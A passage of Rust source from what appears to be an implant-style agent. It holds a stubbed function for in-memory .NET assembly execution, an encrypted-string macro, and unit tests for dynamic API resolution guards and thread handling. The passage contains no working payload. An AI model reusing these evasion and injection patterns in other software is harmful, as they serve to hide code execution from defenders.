    pub unsafe fn run_assembly(
        _assembly_path: &str, _type_name: &str, _method_name: &str,
        _argument: &str, _runtime_version: &str,
    ) -> Result<String, String> {
        #[cfg(target_os = "windows")]
        return Err(crate::agent::scripting::depstub::dep_missing_error(
            crate::agent::scripting::depstub::DEP_INJECTIONPACK,
            "inmem:dotnet",
        ));
        #[cfg(not(target_os = "windows"))]
        Err(aes_str!(".NET hosting is Windows-only"))
    }
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    // Every lazily-resolved wrapper in this file bails when resolve_ptr
    // returns 0. Pin the failure conventions so the zero-path degrades to
    // an error/leak instead of a jump to address 0.
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0));
        assert!(!unresolved(0x7fff_ffff_ffff_0000));
    }

    #[test]
    fn hresult_failed_convention() {
        // CLRCreateInstance returns -1 when the export is unresolved; that
        // must read as failure, and S_OK (0) / S_FALSE (1) must not.
        assert!(hresult_failed(-1));
        assert!(hresult_failed(i32::MIN));
        assert!(!hresult_failed(0));
        assert!(!hresult_failed(1)); // S_FALSE / "already started" is not failure
    }

    // ExitThread's guard cannot fail-return (its signature is `-> !`), so
    // the wrapper parks the thread on the zero-path. The park loop itself
    // is untestable; pin the documented contract instead: parking must
    // never call back into user code, which is what makes the zero-path
    // crash-free. Verified by code review + the source audit test in
    // injection/windows/resolve.rs.
    #[test]
    fn exit_thread_zero_path_is_a_park_not_a_call() {
        let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("src/agent/inmem.rs");
        let text = std::fs::read_to_string(src).expect("inmem.rs readable");
        let start = text.find("fn ExitThread").expect("ExitThread wrapper present");
        let mut end = (start + 900).min(text.len());
        while end < text.len() && !text.is_char_boundary(end) { end += 1; }
        let body = &text[start..end];
        let guard = body.find("if p == 0").expect("ExitThread wrapper must guard the zero resolve");
        let transmute = body.find("std::mem::transmute(p)").expect("wrapper body transmutes p");
        assert!(guard < transmute, "guard must precede the transmute");
        assert!(body.contains("loop"), "zero-path must park the thread");
    }
}
